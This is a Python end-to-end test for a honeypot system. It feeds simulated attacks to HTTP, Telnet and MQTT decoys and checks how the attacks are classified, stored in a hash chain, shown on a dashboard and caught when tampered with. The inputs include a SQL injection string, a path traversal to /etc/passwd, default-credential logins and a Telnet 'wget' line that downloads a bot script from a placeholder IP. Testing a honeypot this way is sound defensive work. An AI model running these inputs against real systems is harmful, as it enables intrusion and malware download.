"""End-to-end: honeypot services -> backend -> database -> hash chain ->
dashboard -> tamper detection -> restore.

The Telnet and MQTT services and the reporter are the real firmware code
built for the PC. The HTTP honeypot depends on the ESP-IDF web server and
cannot run here, so its events are submitted in exactly the JSON shape the
firmware sends. On real hardware, follow docs/HARDWARE_GUIDE.md instead.
"""
import shutil
import sqlite3
import time

import pytest
import requests

from backend.config import Settings
from scripts.backup_db import backup
from tests.firmware.conftest import (  # noqa: F401 - build is a fixture
    MQTT_PORT, TELNET_PORT, Conn, Honeypot, build)
from tests.firmware.test_mqtt_host import connect, publish, subscribe
from tests.test_dashboard_ui import Site, find_chrome, wait_until

DEVICE_TOKEN = "e2e-device-token"
ADMIN = {"Authorization": "Bearer e2e-admin-token"}


def wait_for_events(site, n, timeout=15):
    deadline = time.time() + timeout
    total = 0
    while time.time() < deadline:
        total = requests.get(site.base + "/attacks", headers=ADMIN,
                             timeout=5).json()["total"]
        if total >= n:
            return total
        time.sleep(0.2)
    raise AssertionError(f"expected {n} events, backend has {total}")


def test_full_pipeline(build, tmp_path):
    # 1-2. Backend, database and dashboard (served by the backend at /ui/).
    settings = Settings(
        db_path=str(tmp_path / "e2e.db"), device_token=DEVICE_TOKEN,
        admin_token="e2e-admin-token", checkpoint_key="e2e-checkpoint-key",
        checkpoint_file=str(tmp_path / "anchors.jsonl"), checkpoint_every=5)
    site = Site(settings)
    pot = Honeypot(build("e2e"), env={
        "HG_BACKEND_PORT": str(site.port), "HG_DEVICE_TOKEN": DEVICE_TOKEN})
    try:
        # 3. HTTP honeypot events, in the firmware's JSON shape.
        http_events = [
            ("/admin/login", "POST", "username=admin&password=*****"),
            ("/search", "GET", "query=q=%27%20OR%201%3D1--"),
            ("/cgi-bin/status", "GET", "query=file=../../etc/passwd"),
        ]
        for i, (endpoint, method, payload) in enumerate(http_events):
            r = requests.post(site.base + "/attacks", timeout=5,
                              headers={"X-Device-Token": DEVICE_TOKEN},
                              json={"node_id": "HOST-TEST-NODE",
                                    "event_id": f"http-{i}",
                                    "source_ip": "203.0.113.10",
                                    "protocol": "HTTP", "service": "http",
                                    "endpoint": endpoint, "method": method,
                                    "payload": payload})
            assert r.status_code == 201

        # 4. Telnet: two logins, then commands in the decoy prompt.
        t = Conn(TELNET_PORT)
        for user, password in (("root", "root"), ("admin", "admin123")):
            t.read_until(b"login: ")
            t.send(user + "\r\n")
            t.read_until(b"Password: ")
            t.send(password + "\r\n")
        t.read_until(b"# ")
        t.send("cat /proc/cpuinfo\r\n")
        t.read_until(b"# ")
        t.send("wget http://198.51.100.9/bot.sh\r\n")
        t.read_until(b"# ")
        t.send("exit\r\n")
        t.close()

        # 5. MQTT: connect with credentials, publish, subscribe, disconnect.
        m = Conn(MQTT_PORT)
        m.send(connect(client_id="e2e-client", user="mqtt", password="mqtt"))
        assert m.recv(4) == b"\x20\x02\x00\x00"
        m.send(publish("home/door/cmd", b"unlock", qos=1, pid=1))
        assert m.recv(4) == b"\x40\x02\x00\x01"
        m.send(subscribe([("#", 0)]))
        assert m.recv(5) == b"\x90\x03\x00\x07\x00"
        m.send(b"\xe0\x00")
        m.close()

        # 6. Everything is in the database, classified.
        expected = 3 + 5 + 4
        assert wait_for_events(site, expected) == expected
        conn = sqlite3.connect(settings.db_path)
        stored = conn.execute(
            "SELECT protocol, method, attack_type, payload FROM events "
            "ORDER BY id").fetchall()
        conn.close()
        by_protocol = {}
        for protocol, method, attack_type, payload in stored:
            by_protocol.setdefault(protocol, []).append((method, attack_type))
            assert "admin123" not in (payload or "")      # passwords redacted
        assert by_protocol["HTTP"] == [
            ("POST", "credential_attempt"), ("GET", "sql_injection_attempt"),
            ("GET", "path_traversal_attempt")]
        assert by_protocol["TELNET"] == [
            ("LOGIN", "credential_attempt"), ("LOGIN", "credential_attempt"),
            ("COMMAND", "telnet_command"),
            ("COMMAND", "command_injection_attempt"),
            ("COMMAND", "telnet_command")]
        assert by_protocol["MQTT"] == [
            ("CONNECT", "credential_attempt"), ("PUBLISH", "unknown"),
            ("SUBSCRIBE", "mqtt_wildcard_subscription"),
            ("DISCONNECT", "unknown")]

        # The device's heartbeat makes the node visible.
        deadline = time.time() + 6
        while time.time() < deadline:
            status = requests.get(site.base + "/dashboard/status",
                                  headers=ADMIN, timeout=5).json()
            if status["nodes"]:
                break
            time.sleep(0.2)
        assert status["nodes"][0]["node_id"] == "HOST-TEST-NODE"
        assert status["nodes"][0]["online"] is True

        # 8. The chain verifies, including signed checkpoints and anchors.
        verdict = requests.get(site.base + "/blockchain/verify",
                               headers=ADMIN, timeout=5).json()
        assert verdict["valid"] is True
        assert (verdict["total_events"], verdict["total_blocks"]) == (12, 13)
        assert verdict["checkpoints_signed"] and verdict["external_anchor_file"]
        assert verdict["checkpoints_checked"] == 4        # 2 in DB + 2 anchored

        backup_path = str(tmp_path / "before-tamper.db")
        backup(settings.db_path, backup_path)

        # 7. The dashboard shows the same events (needs Chrome + playwright).
        page = browser = playwright = None
        try:
            from playwright.sync_api import sync_playwright
            playwright = sync_playwright().start()
            chrome = find_chrome()
            browser = (playwright.chromium.launch(
                executable_path=chrome, args=["--no-sandbox"]) if chrome
                else playwright.chromium.launch())
            page = browser.new_page()
            page.route("**/js/config.js", lambda route: route.fulfill(
                content_type="application/javascript",
                body="window.HONEYGUARD_CONFIG = {API_BASE: '', REFRESH_MS: "
                     "700, PAGE_SIZE: 25, CHAIN_BLOCKS_SHOWN: 28};"))
            page.goto(site.base + "/ui/")
            page.wait_for_selector("#token-form:not([hidden])")
            page.fill("#token-input", "e2e-admin-token")
            page.click("#token-form button")
            page.wait_for_selector("#events tbody tr")
            assert page.locator("#events tbody tr").count() == 12
            table = page.inner_text("#events")
            for needle in ("HTTP", "TELNET", "MQTT", "sql injection attempt",
                           "command injection attempt",
                           "mqtt wildcard subscription", "home/door/cmd"):
                assert needle in table, needle
            assert page.inner_text("#seal-title") == "Hash chain intact"
            assert "HOST-TEST-NODE" in page.inner_text("#status")
        except ImportError:
            page = None
        except Exception as exc:                          # noqa: BLE001
            if "Executable doesn't exist" in str(exc):
                page = None
            else:
                raise

        # 9-10. Modify a stored event; verification must fail and say where.
        conn = sqlite3.connect(settings.db_path)
        conn.execute("UPDATE events SET payload='nothing happened' WHERE id=7")
        conn.commit()
        conn.close()
        verdict = requests.get(site.base + "/blockchain/verify",
                               headers=ADMIN, timeout=5).json()
        assert verdict["valid"] is False
        assert [(f["code"], f["event_id"]) for f in verdict["failures"]] == [
            ("EVENT_CONTENT_MISMATCH", 7)]
        if page:
            page.wait_for_selector("#seal[data-state=breach]", timeout=6000)
            assert "EVENT_CONTENT_MISMATCH" in page.inner_text("#failures")

        # 11. Restore the backup; verification passes again.
        shutil.copyfile(backup_path, settings.db_path)
        verdict = requests.get(site.base + "/blockchain/verify",
                               headers=ADMIN, timeout=5).json()
        assert verdict["valid"] is True and verdict["total_events"] == 12
        if page:
            page.wait_for_selector("#seal[data-state=sound]", timeout=6000)

        if browser:
            browser.close()
        if playwright:
            playwright.stop()
        if page is None:
            pytest.skip("pipeline, tamper detection and restore passed; the "
                        "dashboard step needs playwright and Chrome")
        assert pot.sanitizer_findings() == []
    finally:
        pot.stop()
        site.stop()
